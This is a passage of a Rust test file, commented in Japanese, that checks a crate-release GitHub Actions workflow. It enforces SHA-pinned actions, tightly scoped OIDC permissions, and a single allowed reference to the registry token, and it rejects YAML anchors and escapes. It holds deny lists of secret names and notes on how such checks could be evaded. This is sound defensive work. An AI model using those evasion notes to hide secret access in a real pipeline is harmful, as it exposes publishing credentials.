    // 失敗経路が 3 つ（publish で空・形式不正・不一致）残っていること。
    let exits = run_body.matches("exit 1").count();
    if exits < 3 {
        return Err(format!(
            "`{name}` の検証ステップの `exit 1` が {exits} 個（3 個以上必要）"
        ));
    }
    // ステップ直下に `if` / `continue-on-error` を持たない（`run:` の前後どちらでも検出）。
    for (key, _) in step_keys(step) {
        if key == "if" || key == "continue-on-error" || key == UNPARSABLE_KEY {
            return Err(format!("`{name}` の検証ステップが `{key}:` を持つ"));
        }
    }
    // `shell` はステップ直下で `bash` と完全一致（`bash -n {0}` 等は拒否）。
    let shell = step_keys(step)
        .into_iter()
        .find(|(k, _)| k == "shell")
        .map(|(_, v)| v);
    if shell.as_deref() != Some("bash") {
        return Err(format!(
            "`{name}` の検証ステップの `shell` が `bash` でない（実際: {shell:?}）"
        ));
    }
    // guard が読む 3 変数は、ステップ直下の `env:` の直下にあり式が完全一致すること
    // （`with:` など別キーのブロックへ移した場合は拒否する）。
    for (var, expr) in [
        ("RELEASE_MODE", "${{ inputs.mode }}"),
        ("RELEASE_EXPECTED_SHA", "${{ inputs.expected_sha }}"),
        ("RELEASE_RUN_SHA", "${{ github.sha }}"),
    ] {
        if nested_value(step, "env", var).as_deref() != Some(expr) {
            return Err(format!(
                "`{name}` の検証ステップの `env.{var}` が `{expr}` でない"
            ));
        }
    }
    // run 本文へ式を直接展開しない。
    if run_body.contains("${{") {
        return Err(format!("`{name}` の検証ステップの run 本文に式展開がある"));
    }
    // エラーメッセージへ入力値を展開しない。
    for line in run_body.lines().filter(|l| l.contains("::error::")) {
        if line.contains("${") {
            return Err(format!("`{name}` の ::error:: 行に変数展開がある"));
        }
    }
    // 文字列断片だけでなく実際に bash で実行して終了コードを確認する。
    check_guard_behavior(name, &script)
}

/// publish ジョブ固有の不変条件（package・build・verify 依存・continue-on-error 不在・Checkout の SHA 固定）。
fn check_publish_extras(publish: &str) -> Result<(), String> {
    let steps_at = publish
        .find("\n    steps:")
        .ok_or("publish に steps が無い")?;
    let header = &publish[..steps_at];
    let keys = job_keys(header);
    if keys.iter().any(|(k, _)| k == UNPARSABLE_KEY) {
        return Err("publish ジョブ直下に解釈できないキー表記がある".into());
    }
    if !keys
        .iter()
        .any(|(k, v)| k == "needs" && v == "[package, build, verify]")
    {
        return Err(
            "publish は `needs: [package, build, verify]` を維持する必要がある（build・verify の両方の成功が公開の条件）".into(),
        );
    }
    if keys.iter().any(|(k, _)| k == "continue-on-error") {
        return Err("publish ジョブが continue-on-error を持つ".into());
    }
    // 実行条件: publish モードのみ。状態関数で verify 失敗後も走る形にしない。
    let cond = keys
        .iter()
        .find(|(k, _)| k == "if")
        .map(|(_, v)| v.as_str())
        .ok_or("publish ジョブに `if:` が無い")?;
    if cond != "${{ inputs.mode == 'publish' }}" {
        return Err(format!("publish ジョブの `if:` が想定と異なる: {cond}"));
    }
    for banned in ["always()", "failure()", "cancelled()", "success()"] {
        if cond.contains(banned) {
            return Err(format!("publish ジョブの `if:` に `{banned}` がある"));
        }
    }
    let checkout = find_checkout(publish)?;
    if nested_value(&checkout, "with", "ref").as_deref() != Some("${{ github.sha }}") {
        return Err("publish の Checkout の `with.ref` が `${{ github.sha }}` でない".into());
    }
    Ok(())
}

/// `uses:` の値（行末コメント除去後）が `<owner>/<repo>[/<path>]@<40 桁の小文字 16 進>` か。
/// ローカル（`./`）・`docker://`・クォート付き・ブランチ/タグ・認識できない表記は全て false
/// （許可リストによる反転判定。未知の表記は自動的に拒否される）。
fn is_sha_pinned_uses(value: &str) -> bool {
    // YAML の行末コメント（` # v7.0.1` 等）だけを除く。クォートや `|` 等は除去しない。
    let v = value.split(" #").next().unwrap_or("").trim();
    let Some((target, sha)) = v.split_once('@') else {
        return false;
    };
    let target_ok = !target.is_empty()
        && target.contains('/')
        && !target.starts_with(['.', '/'])
        && !target.ends_with('/')
        && target
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-' | '/'));
    let sha_ok = sha.len() == 40 && sha.chars().all(|c| matches!(c, '0'..='9' | 'a'..='f'));
    target_ok && sha_ok
}

/// publish ジョブ（`CARGO_REGISTRY_TOKEN` を扱う）の全 `uses:` が SHA 固定であること
/// （イシュー #3925）。ステップ直下の `uses` に加え、job-level `uses`（reusable workflow）と
/// 解釈できないキー表記も違反に倒す。publish ジョブが見つからない場合も fail-closed。
/// 対象は直接の `uses:` のみで、`run:` のコード・`container` / `services`・SHA 固定 action の
/// 内部で取得される可変参照は検査しない。
///
/// 範囲は `job_range` を**コメント除去後の本文**へ適用して決める（`jobs()` の publish と同じ）。
/// コメント行が無いためコメントでは範囲が終わらず、`publish` の一部が検査から漏れる fail-open を
/// 避けつつ、後続ジョブの `uses:` は含めない。
fn check_publish_pinned_uses(contents: &str) -> Result<(), String> {
    check_job_pinned_uses(contents, "publish")
}

/// verify ジョブの全 `uses:` が SHA 固定であること。publish は `--no-verify` で verify の検証結果に
/// 依存するため、verify でも可変参照の action を実行させない（`check_publish_pinned_uses` と同じ検査）。
fn check_verify_pinned_uses(contents: &str) -> Result<(), String> {
    check_job_pinned_uses(contents, "verify")
}

/// package ジョブの全 `uses:` が SHA 固定であること（イシュー #3943）。package がダイジェストを確定し、
/// verify・publish はその値を基準にするため、package でも可変参照の action を実行させない。
fn check_package_pinned_uses(contents: &str) -> Result<(), String> {
    check_job_pinned_uses(contents, "package")
}

/// build ジョブの全 `uses:` が SHA 固定であること（codex round 8 の P1）。build は照合済みの .crate を検証ビルド
/// し、publish はその成功を前提にするため、build でも可変参照の action を実行させない。
fn check_build_pinned_uses(contents: &str) -> Result<(), String> {
    check_job_pinned_uses(contents, "build")
}

fn check_job_pinned_uses(contents: &str, job: &str) -> Result<(), String> {
    let body = strip_comments(contents);
    let (start, end) = job_range(&body, job)?;
    // 先頭の `\n` を含めて `split_steps` の `\n    steps:` 検索と整合させる。
    let publish = body[start - 1..end].to_string();
    for l in outside_steps(&publish).lines() {
        if l.starts_with("    ") && !l.starts_with("     ") {
            if let Some((k, _)) = key_line(l.trim_start()) {
                if k == "uses" || k == UNPARSABLE_KEY {
                    return Err(format!("{job} のジョブ直下に `{k}` がある: {l}"));
                }
            }
        }
    }
    for (i, step) in split_steps(&publish)?.iter().enumerate() {
        for (key, value) in step_keys(step) {
            if key == UNPARSABLE_KEY {
                return Err(format!(
                    "{job} の {} 番目のステップに解釈できないキー表記がある: {value}",
                    i + 1
                ));
            }
            if key == "uses" && !is_sha_pinned_uses(&value) {
                return Err(format!(
                    "{job} の {} 番目のステップの `uses: {value}` が 40 桁 SHA 固定でない",
                    i + 1
                ));
            }
        }
    }
    Ok(())
}

/// ジョブ見出し行か。`  <name>:` ちょうど（インデント 2・キーは英数字・`_`・`-`・
/// コロンの後ろは行末の空白のみ）。値・コメントの付く行（`  b: *x`・`  b: {}`・`  b: y"`）、
/// 引用符付きキー・`? key`・キー前後の空白・インデント 2 以外は全て false（許可リスト）。
fn is_job_heading(line: &str) -> bool {
    let Some(key) = line
        .trim_end()
        .strip_prefix("  ")
        .and_then(|r| r.strip_suffix(':'))
    else {
        return false;
    };
    !key.is_empty()
        && key
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')
}

/// `jobs:` の終了を示せる、GitHub Actions のトップレベルキー（許可リスト）。
const WORKFLOW_TOP_LEVEL_KEYS: [&str; 7] = [
    "name",
    "run-name",
    "on",
    "permissions",
    "env",
    "defaults",
    "concurrency",
];

/// カラム 0 の `<key>:` ちょうど（行末の空白以外の値・コメント・引用符なし）で、`key` が
/// `WORKFLOW_TOP_LEVEL_KEYS` の 1 つか。`jobs:` 自身や許可リスト外のキーは false。
fn is_workflow_top_level_key(line: &str) -> bool {
    line.trim_end()
        .strip_suffix(':')
        .is_some_and(|k| WORKFLOW_TOP_LEVEL_KEYS.contains(&k))
}

/// 範囲の Err 文言（テストが理由まで照合する）。
const ERR_JOBS_KEY: &str = "カラム 0 の `jobs:` キー";
const ERR_HEADING_LINE: &str = "見出し行が";
const ERR_NOT_JOB_HEADING: &str = "正規のジョブ見出し";
const ERR_NOT_TOP_KEY: &str = "許可リストのトップレベルキー";
const ERR_COMMENT_IN_JOB: &str = "途中にインデント 2 以下のコメント行";

/// ブロック本文 `body`（見出し行の次の行から）の終端を、`body` 内の相対位置で返す。終端は
/// 「内側（インデント `inside_indent` 以上）でない次の実行行」で、`is_boundary` を満たせば
/// その行頭、満たさなければ Err。本文末は正常な終端。空行は読み飛ばす。内側でないコメント行に
/// 当たったら、空行・コメント行を読み飛ばして最初の実行行を見る。境界か本文末なら最初の
/// コメント行の先頭を終端にする（コメントは外側）。内側の行が続く場合は `mid_comment_err` なら
/// ジョブの途中のコメントで範囲が縮むため Err、そうでなければコメントは内側として続ける。
/// コメント行の扱いはここだけで決める。
fn block_end(
    what: &str,
    expected: &str,
    body: &str,
    inside_indent: usize,
    is_boundary: fn(&str) -> bool,
    mid_comment_err: bool,
) -> Result<usize, String> {
    let inside = " ".repeat(inside_indent);
    let mut off = 0;
    // 終端候補のコメント行（連なりの先頭）の行頭。
    let mut comment_at: Option<usize> = None;
    for l in body.split_inclusive('\n') {
        let line_off = off;
        off += l.len();
        if l.trim().is_empty() {
            continue;
        }
        let low = !l.starts_with(&inside);
        if l.trim_start().starts_with('#') {
            if low && comment_at.is_none() {
                comment_at = Some(line_off);
            }
            continue;
        }
        match (comment_at, low) {
            (Some(c), true) if is_boundary(l) => return Ok(c),
            (None, true) if is_boundary(l) => return Ok(line_off),
            (Some(_), true) | (None, true) => {
                let after = if comment_at.is_some() {
                    "（直前にコメント行がある）"
                } else {
                    ""
                };
                return Err(format!(
                    "`{what}` の終端の行が{expected}でない{after}: {l:?}"
                ));
            }
            (Some(_), false) if mid_comment_err => {
                return Err(format!(
                    "`{what}` の{ERR_COMMENT_IN_JOB}がある（後続の行 {l:?} は内側）"
                ));
            }
            (Some(_), false) => comment_at = None,
            (None, false) => {}
        }
    }
    Ok(comment_at.unwrap_or(body.len()))
}

/// `jobs:` の範囲 `[start, end)`（`start` は `jobs:` 行の次の行頭）。カラム 0 の `jobs` キーが
/// ちょうど 1 件で、行が `jobs:` ちょうどであること（`jobs: {}`・`"jobs":`・重複は Err）。
/// 終端は次のカラム 0 の実行行で、許可リストのトップレベルキーでなければ Err、または本文末
/// （コメントの扱いは `block_end`）。見出しをこの範囲内だけで探すため、`jobs:` の外の同名キーは
/// ジョブ見出しにならず、`jobs:` の外へ出たジョブは「見出しがない」になる。
fn jobs_block(raw: &str) -> Result<(usize, usize), String> {
    let mut found: Vec<(usize, &str)> = Vec::new();
    let mut off = 0;
    for l in raw.split_inclusive('\n') {
        let is_jobs_key = !l.starts_with(' ')
            && l.split_once(':')
                .is_some_and(|(k, _)| k.trim().trim_matches(['"', '\'']) == "jobs");
        if is_jobs_key {
            found.push((off, l));
        }
        off += l.len();
    }
    let [(at, line)] = found.as_slice() else {
        return Err(format!(
            "{ERR_JOBS_KEY}がちょうど 1 件でない（{} 件）",
            found.len()
        ));
    };
    if line.trim_end() != "jobs:" {
        return Err(format!(
            "{ERR_JOBS_KEY}の行が `jobs:` ちょうどでない: {line:?}"
        ));
    }
    let start = at + line.len();
    let end = start
        + block_end(
            "jobs:",
            ERR_NOT_TOP_KEY,
            &raw[start..],
            1,
            is_workflow_top_level_key,
            false,
        )?;
    Ok((start, end))
}

/// ジョブ `name` の範囲（`[start, end)`、`start` は見出し行の先頭）。`jobs()` の verify / publish
/// と `check_publish_pinned_uses`・`check_token_secret_only_in_publish` が共有する唯一の範囲の
/// 決め方。見出し `  <name>:` は `jobs_block` の範囲内でちょうど 1 件であること。`end` は次の
/// ジョブ見出しの行頭か `jobs:` の終わりで、別々のジョブの範囲は重ならない。終端より後ろは範囲の
/// 外側で、`check_token_secret_only_in_publish` の secrets 検査の対象になる。
///
/// 終端の規則（`block_end`）: インデント 2 以下の次の実行行（空行・コメント行を除く）が次の
/// 見出しか `jobs:` の終わりなら、その手前（直前にコメント行があれば最初のコメント行の先頭）。
/// 見出し行が `  <name>:` ちょうどでない、見出しが無い・複数、終端の行が正規の見出しでない
/// （インデント 1 の行・引用符付きキー・`? key`・値の付く見出しなど）、ジョブの途中の
/// インデント 2 以下のコメントは、範囲が曖昧になり fail-open し得るため Err にする。
///
/// 適用先は呼び出し側が選ぶ。コメント除去後の本文（`jobs()`・`check_publish_pinned_uses`）では
/// コメントが無く範囲が欠けない。生の本文（コメント・ブロックスカラーを含む）へ適用する
/// `check_token_secret_only_in_publish` では上記のコメントの規則が働く。
///
/// 限界: 判定は行ベースで、YAML 仕様に反する字下げの複数行引用符スカラー等の内部に、見出し行
/// そのもの（`  later:`）を偽装した書き方は検知の対象外。値や引用符が続く偽装
/// （`  later: y"`）は見出しにならないため Err になる。YAML パーサを持たない契約テストの
/// 範囲を超える。
fn job_range(raw: &str, name: &str) -> Result<(usize, usize), String> {
    let (jobs_start, jobs_end) = jobs_block(raw)?;
    let prefix = format!("  {name}:");
    let mut hits: Vec<(usize, &str)> = Vec::new();
    let mut off = jobs_start;
    for l in raw[jobs_start..jobs_end].split_inclusive('\n') {
        if l.starts_with(&prefix) {
            hits.push((off, l));
        }
        off += l.len();
    }
    let [(start, line)] = hits.as_slice() else {
        return Err(format!(
            "`jobs:` 内に `  {name}:` ジョブ見出しがちょうど 1 件でない（{} 件）",
            hits.len()
        ));
    };
    if !is_job_heading(line) {
        return Err(format!(
            "`{name}` ジョブの{ERR_HEADING_LINE} `  {name}:` ちょうどでない: {line:?}"
        ));
    }
    let body_at = start + line.len();
    let end = body_at
        + block_end(
            &format!("{name} ジョブ"),
            &format!("{ERR_NOT_JOB_HEADING}（`  <name>:`）"),
            &raw[body_at..jobs_end],
            3,
            is_job_heading,
            true,
        )?;
    Ok((*start, end))
}

/// publish ジョブの外側では `secrets` という語も `CARGO_REGISTRY_TOKEN` も一切使わない
/// （イシュー #3925）。別ジョブへ置くと、可変参照のコードと同じジョブでトークンを使えて
/// しまう。表記を列挙せず全面拒否の反転判定にする: 生の本文（コメント・`run: |` の本文を
/// 含む。Actions は式をシェル実行前に評価するためコメント内の `${{ secrets.X }}` も有効）の
/// publish 以外の範囲を、空白・引用符（`'` `"`）・`\` を除き小文字化して `secrets` /
/// `cargo_registry_token` を探す（`secrets: 'inherit'`・`"secrets": inherit`・
/// `${{ secrets . X }}`・別名のシークレットも拒否）。`\` を除くため、二重引用符スカラーの
/// 行継続 `"sec\⏎rets"` のように綴りを分割しても連結されて検出される（除去は照合を増やす
/// 方向にしか働かない）。シェルの行継続 `curl \⏎ -sSf` は綴りに `secrets` を含まなければ
/// 通る。綴りを迂回できる YAML のエスケープ（`\x` `\u` `\U`）は、外側にあれば拒否する。
/// `check_token_only_in_steps`（ジョブ直下の `env` 等）とは独立の検査。
fn check_token_secret_only_in_publish(contents: &str) -> Result<(), String> {
    let (start, end) = job_range(contents, "publish")?;
    let outside = format!("{}{}", &contents[..start], &contents[end..]);
    for esc in ["\\x", "\\u", "\\U"] {
        if outside.contains(esc) {
            return Err(format!(
                "publish ジョブ以外に YAML エスケープ `{esc}` がある"
            ));
        }
    }
    let norm: String = outside
        .chars()
        .filter(|c| !c.is_whitespace() && !matches!(*c, '\'' | '"' | '\\'))
        .flat_map(char::to_lowercase)
        .collect();
    for needle in [
        "secrets",
        "cargo_registry_token",
        "crates-io-auth-action",
        "steps.auth.outputs",
    ] {
        if norm.contains(needle) {
            return Err(format!("publish ジョブ以外に `{needle}` がある"));
        }
    }
    Ok(())
}

/// release.yml のどこにも（publish ジョブ内・コメント・`run:` 本文を含めて）`secrets` を使わない
/// （イシュー #3943）。公開は Trusted Publishing の短期トークンだけで行い、長期シークレットの
/// 供給経路を残さない。`check_token_secret_only_in_publish` が publish の外側を拒否するのに対し、
/// こちらは publish の内側も拒否する（拒否の範囲は広がるだけで、外側の検査は維持する）。
/// 正規化は外側検査と同じ（空白・引用符・`\` を除き小文字化）。YAML エスケープ（`\x` 等）で
/// 綴りを迂回できるため、それらも拒否する。
fn check_no_secrets_reference(contents: &str) -> Result<(), String> {
    for esc in ["\\x", "\\u", "\\U"] {
        if contents.contains(esc) {
            return Err(format!("release.yml に YAML エスケープ `{esc}` がある"));
        }
    }
    let norm: String = contents
        .chars()
        .filter(|c| !c.is_whitespace() && !matches!(*c, '\'' | '"' | '\\'))
        .flat_map(char::to_lowercase)
        .collect();
    if norm.contains("secrets") {
        return Err("release.yml に `secrets` の参照がある".into());
    }
    Ok(())
}

/// `&` が YAML のノード位置（アンカー記法になり得る位置）か。行頭、または空白・
/// `[` `{` `,` `:` `-` `?` の直後。`2>&1`・`>&2` は直前が `>` なので該当しない。
fn is_anchor_context(prev: Option<char>) -> bool {
    prev.is_none_or(|c| c.is_whitespace() || matches!(c, '[' | '{' | ',' | ':' | '-' | '?'))
}

/// `chars[i..i + 2]` が `&&` で、シェルや式の論理積として読める位置か。次の全てを満たす場合のみ
/// true: `&&` の直後が空白か行末、同じ行の手前に空白以外の文字があり、その最後の非空白文字が
/// `:` `-` `?` `[` `{` `,` のいずれでもなく、直前のトークン（空白区切り）が `!`（YAML タグ）で
/// 始まらない。`KEY: && v`・`- && v`・`!!str && v`・行頭の `&& v` は名前が `&` のアンカー
/// （YAML として有効）になり得るので false。
fn is_logical_and(chars: &[char], i: usize) -> bool {
    if chars.get(i + 2).is_some_and(|c| !c.is_whitespace()) {
        return false;
    }
    let before: String = chars[..i].iter().collect();
    let before = before.trim_end();
    let Some(last) = before.chars().last() else {
        return false;
    };
    if matches!(last, ':' | '-' | '?' | '[' | '{' | ',') {
        return false;
    }
    !before
        .rsplit(char::is_whitespace)
        .next()
        .is_some_and(|tok| tok.starts_with('!'))
}

/// ファイル全体で YAML のアンカー（`&name`）を使わない（イシュー #3925）。`publish` 内で
/// アンカーを付けたシークレット式を後続ジョブがエイリアスで参照すると、`publish` の外には
/// エイリアス名しか残らず `secrets` の外側検査をすり抜ける。表記ごと fail-closed で拒否する。
///
/// エイリアス `*name` と merge key `<<: *x` は検査しない。アンカー（`&name`）が無ければ YAML
/// エラーで成立せず、アンカーはこの検査で拒否されるため。`*` を見ると `ls *.crate` のような
/// シェルのグロブを誤拒否する。生の本文の各行（コメント・ブロックスカラーを含む）を見る。
/// `&` がノード位置（`is_anchor_context`）にあり、直後が非空白ならアンカーとして拒否する。
/// 例外は `is_logical_and` を満たす `&&`（`[ a ] && [ b ]` 等）のみ。`cmd &`・`x & y` は
/// 直後が空白で対象外、2 文字目の `&` は 1 文字目の判定で扱い二重に判定しない。
/// 安全側の拒否: `&>file`・`&&cmd`（空白なし）・行頭の `&&`。YAML タグ `!` は対象外。
fn check_no_yaml_anchor(contents: &str) -> Result<(), String> {
    for l in contents.lines() {
        let chars: Vec<char> = l.chars().collect();
        for (i, &c) in chars.iter().enumerate() {
            if c != '&' || !is_anchor_context(i.checked_sub(1).map(|j| chars[j])) {
                continue;
            }
            let Some(&next) = chars.get(i + 1) else {
                continue;
            };
            if next.is_whitespace() {
                continue;
            }
            if next == '&' && is_logical_and(&chars, i) {
                continue;
            }
            return Err(format!("YAML のアンカー（`&name`）がある: {l}"));
        }
    }
    Ok(())
}

/// 空白・引用符（`'` `"`）・`\` を除き小文字化する（綴りの崩しで検査を迂回させない正規化）。
fn norm(s: &str) -> String {
    s.chars()
        .filter(|c| !c.is_whitespace() && !matches!(*c, '\'' | '"' | '\\'))
        .flat_map(char::to_lowercase)
        .collect()
}

/// `permissions:` の入れ子（`indent` 桁より深い非空行）を `lines` から取り出す。
fn permissions_block(lines: &[&str], heading: &str, indent: usize) -> Result<Vec<String>, String> {
    let mut at = lines.iter().enumerate().filter(|(_, l)| **l == heading);
    let (i, _) = at.next().ok_or(format!("`{heading}` が無い"))?;
    if at.next().is_some() {
        return Err(format!("`{heading}` が複数ある"));
    }
    Ok(lines[i + 1..]
        .iter()
        .take_while(|l| l.trim().is_empty() || l.len() - l.trim_start().len() > indent)
        .filter(|l| !l.trim().is_empty())
        .map(|l| l.to_string())
        .collect())
}

/// OIDC 権限（`id-token`）の範囲を固定する（イシュー #3944）。`id-token: write` はジョブの全ステップへ
/// 効くため、publish ジョブの `permissions` 以外（ワークフロー直下・package・build・verify・追加ジョブ・
/// `write-all` 等の一括指定）にあれば拒否する。publish の `permissions` は 2 行、package・build の
/// `permissions` は `contents: read` の 1 行と完全一致（イシュー #3943）。
fn check_permissions_scope(contents: &str) -> Result<(), String> {
    let body = strip_comments(contents);
    let lines: Vec<&str> = body.lines().collect();
    let top = permissions_block(&lines, "permissions:", 0)
        .map_err(|e| format!("ワークフロー直下の `permissions` が不正: {e}"))?;
    if top != ["  contents: read"] {
        return Err(format!(
            "ワークフロー直下の `permissions` が `contents: read` だけでない: {top:?}"
        ));
    }
    let Jobs {
        package,
        build,
        verify,
        publish,
    } = jobs(contents)?;
    let nv = norm(&verify);
    if nv.contains("permissions") || nv.contains("id-token") {
        return Err("`verify` に `permissions` / `id-token` がある（依存のビルドコードが動くため OIDC 権限を持たせない）".into());
    }
    // package（イシュー #3943）は `contents: read` の 1 行だけ。OIDC 権限を持たせない。
    if norm(&package).contains("id-token") {
        return Err("`package` に `id-token` がある（package は OIDC 権限を持たない）".into());
    }
    let pkg_lines: Vec<&str> = package.lines().collect();
    let pkg_block = permissions_block(&pkg_lines, "    permissions:", 4)
        .map_err(|e| format!("package の `permissions` が不正: {e}"))?;
    if pkg_block != ["      contents: read"] {
        return Err(format!(
            "package の `permissions` が `contents: read` の 1 行と一致しない: {pkg_block:?}"
        ));
    }
    // build（照合済みパッケージの検証ビルド、codex round 8 の P1）は依存のビルドコードを実行するため、
    // OIDC 権限を持たせない（`contents: read` の 1 行だけ）。
    if norm(&build).contains("id-token") {
        return Err(
            "`build` に `id-token` がある（依存のビルドコードが動くため OIDC 権限を持たせない）"
                .into(),
        );
    }
    let build_lines: Vec<&str> = build.lines().collect();
    let build_block = permissions_block(&build_lines, "    permissions:", 4)
        .map_err(|e| format!("build の `permissions` が不正: {e}"))?;
    if build_block != ["      contents: read"] {
        return Err(format!(
            "build の `permissions` が `contents: read` の 1 行と一致しない: {build_block:?}"
        ));
    }
    let all = norm(&body);
    let n = all.matches("id-token").count();
    if n != 1 || all.contains("id_token") {
        return Err(format!(
            "`id-token` が publish ジョブの `permissions` 以外にある（出現 {n} 回）"
        ));
    }
    for bulk in ["write-all", "read-all"] {
        if all.contains(bulk) {
            return Err(format!("`permissions` の一括指定 `{bulk}` がある"));
        }
    }
    let count = all.matches("permissions").count();
    if count != 4 {
        return Err(format!(
            "`permissions` がワークフロー直下と package・build・publish の 4 箇所だけでない（{count} 回）"
        ));
    }
    let pub_lines: Vec<&str> = publish.lines().collect();
    let block = permissions_block(&pub_lines, "    permissions:", 4)
        .map_err(|e| format!("publish の `permissions` が不正: {e}"))?;
    if block != ["      contents: read", "      id-token: write"] {
        return Err(format!(
            "publish の `permissions` が `contents: read` と `id-token: write` の 2 行と一致しない: {block:?}"
        ));
    }
    Ok(())
}

/// 認証 action の固定: フル SHA 固定・ファイル全体でちょうど 1 回（publish ジョブ内）・
/// 承認 SHA の検証（先頭ステップ）より後・`id: auth`。
fn check_auth_action(contents: &str) -> Result<(), String> {
    let body = strip_comments(contents);
    let n = norm(&body).matches("crates-io-auth-action").count();
    if n != 1 {
        return Err(format!(
            "認証 action がワークフロー全体でちょうど 1 回でない（{n} 回）"
        ));
    }
    let Jobs { publish, .. } = jobs(contents)?;
    let steps = split_steps(&publish)?;
    let hits: Vec<usize> = (0..steps.len())
        .filter(|&i| {
            step_keys(&steps[i])
                .iter()
                .any(|(k, v)| k == "uses" && v.starts_with(AUTH_ACTION))
        })
        .collect();
    let [idx] = hits[..] else {
        return Err("認証 action が publish ジョブにちょうど 1 回でない".into());
    };
    let keys = step_keys(&steps[idx]);
    let uses = keys
        .iter()
        .find(|(k, _)| k == "uses")
        .map(|(_, v)| v.as_str())
        .unwrap_or_default();
    if !is_sha_pinned_uses(uses) {
        return Err(format!("認証 action が 40 桁 SHA 固定でない: {uses}"));
    }
    if idx == 0 {
        return Err("認証 action が承認 SHA の検証より後にない".into());
    }
    let guard_idx = steps
        .iter()
        .position(|s| {
            step_keys(s)
                .iter()
                .any(|(k, v)| k == "name" && *v == format!("\"{GUARD_STEP_NAME}\""))
        })
        .ok_or("publish に承認 SHA の検証ステップが無い")?;
    if idx <= guard_idx {
        return Err("認証 action が承認 SHA の検証より後にない".into());
    }
    let ids = steps
        .iter()
        .flat_map(|s| step_keys(s))
        .filter(|(k, v)| k == "id" && v == "auth")
        .count();
    if ids != 1 || !keys.iter().any(|(k, v)| k == "id" && v == "auth") {
        return Err("認証ステップの `id: auth` がちょうど 1 つ（認証ステップ自身）でない".into());
    }
    Ok(())
}

/// `${{ ... }}` の中身を列挙する（閉じが無ければ残り全部）。
fn expressions(text: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut rest = text;
    while let Some(i) = rest.find("${{") {
        let after = &rest[i + 3..];
        match after.find("}}") {
            Some(j) => {
                out.push(after[..j].to_string());
                rest = &after[j + 2..];
            }
            None => {
                out.push(after.to_string());
                break;
            }
        }
    }
    out
}

/// 認証出力（`steps` コンテキスト）の参照を、publish の `cargo publish` ステップの env にある
/// `CARGO_REGISTRY_TOKEN: ${{ steps.auth.outputs.token }}` の 1 行だけに限る。表記を列挙せず、
/// 式（`${{ }}`・生の本文のコメントや `run:` 内を含む）と `if:` の値に `steps` を含むものを
/// 全て数え、所定の式ちょうど 1 件でなければ拒否する（`steps['auth']`・`STEPS.auth`・
/// `toJSON(steps)`・`steps.*` 等の間接参照も `steps` を含むため拒否側に倒れる）。
fn check_auth_output_reference(contents: &str) -> Result<(), String> {
    const ALLOWED_EXPR: &str = " steps.auth.outputs.token ";
    const ALLOWED_VALUE: &str = "${{ steps.auth.outputs.token }}";
    // package ジョブの `outputs`（イシュー #3943）が持つ、ダイジェストステップの出力を参照する式。
    // トークンとは無関係な公開物のダイジェストで、ちょうど 1 件だけ許す（件数は下で確認する）。
    let mut refs: Vec<String> = expressions(contents)
        .into_iter()
        .filter(|e| e.to_lowercase().contains("steps"))
        .collect();
    let digest_refs = refs.iter().filter(|e| *e == DIGEST_OUTPUT_EXPR).count();
    if digest_refs != 1 {
        return Err(format!(
            "ダイジェスト出力の参照（式 `{DIGEST_OUTPUT_EXPR}`）がちょうど 1 件でない（{digest_refs} 件）"
        ));
    }
    refs.retain(|e| e != DIGEST_OUTPUT_EXPR);
    for l in strip_comments(contents).lines() {
        let t = l.trim_start().trim_start_matches("- ");
        if let Some((k, v)) = split_kv(t) {
            let block = matches!(v.chars().next(), Some('|' | '>'));
            if k == "if" && (v.to_lowercase().contains("steps") || block) {
                refs.push(v);
            }
        }
    }
    if refs.len() != 1 || refs[0] != ALLOWED_EXPR {
        return Err(format!(
            "認証出力の参照が所定の 1 箇所（`{ALLOWED_VALUE}`）だけでない: {refs:?}"
        ));
    }
    // `CARGO_REGISTRY_TOKEN` の綴りは、公開と事後照合のステップの env の 1 行と、`cargo publish` の直後の
    // `unset` の 1 行の 2 回だけ（codex round 10 の P1）。全体の数（行をまたぐ綴りの崩しも拾う）と、綴りを含む
    // 行の完全一致の両方で確かめる。
    let body = strip_comments(contents);
    let token_lines: Vec<&str> = body
        .lines()
        .filter(|l| norm(l).contains("cargo_registry_token"))
        .map(str::trim)
        .collect();
    if norm(&body).matches("cargo_registry_token").count() != 2
        || token_lines != [TOKEN_ENV.trim(), "unset CARGO_REGISTRY_TOKEN"]
    {
        return Err(format!(
            "`CARGO_REGISTRY_TOKEN` の綴りが env の 1 行と `unset` の 1 行の 2 回だけでない: {token_lines:?}"
        ));
    }
    let Jobs { publish, .. } = jobs(contents)?;
    let steps = split_steps(&publish)?;
    let holders: Vec<usize> = (0..steps.len())
        .filter(|&i| nested_value(&steps[i], "env", "CARGO_REGISTRY_TOKEN").is_some())
        .collect();
    let [h] = holders[..] else {
        return Err(
            "publish に `CARGO_REGISTRY_TOKEN` を env に持つステップがちょうど 1 つでない".into(),
        );
    };
    if nested_value(&steps[h], "env", "CARGO_REGISTRY_TOKEN").as_deref() != Some(ALLOWED_VALUE) {
        return Err(format!(
            "`cargo publish` ステップの env の `CARGO_REGISTRY_TOKEN` が `{ALLOWED_VALUE}` でない"
        ));
    }
    let auth = steps
        .iter()
        .position(|s| step_keys(s).iter().any(|(k, v)| k == "id" && v == "auth"))
        .ok_or("認証ステップ（`id: auth`）が無い")?;
    if auth >= h {
        return Err("認証ステップが `cargo publish` ステップより後ろにある".into());
    }
    Ok(())
}

/// publish ジョブで `cargo publish` の綴りを含む行（コメント除去後・trim 後・ステップ名を除く）の完全一致リスト。
/// 実行は先頭の 1 行だけで、残りは固定文のエラーの行（codex round 10 の P1）。実行は coreutils の timeout で
/// 600 秒（KILL まで 30 秒）の上限を付ける（codex round 12 の P1。上限の値は `check_publish_time_budget` が予算と突き合わせる）。
const PUBLISH_CARGO_PUBLISH_LINES: [&str; 4] = [
    "if timeout --kill-after=30s 600s cargo publish -p \"${RELEASE_CRATE}\" --locked --no-verify; then",
    UNCONFIRMED_RC_NONZERO_LINE,
    UNCONFIRMED_RC_ZERO_LINE,
    PUBLISHED_BUT_FAILED_LINE,
];

/// トークンを持つ間に実行する行（公開と事後照合のステップの `run:` の先頭から `unset` まで、trim 後・空行除く）。
/// 全文固定とは独立に、トークンが見える範囲をこの行の並びに限る（curl・jq・timeout の存在確認・期待値の形式確認・
/// URL の計算・一時ファイルの作成・timeout で上限を付けて終了コードを保持する `cargo publish`・`unset`）。curl・jq を呼ぶ行は
/// `unset` より後ろにしか置けない。
const PUBLISH_TOKEN_SCOPE_LINES: [&str; 35] = [
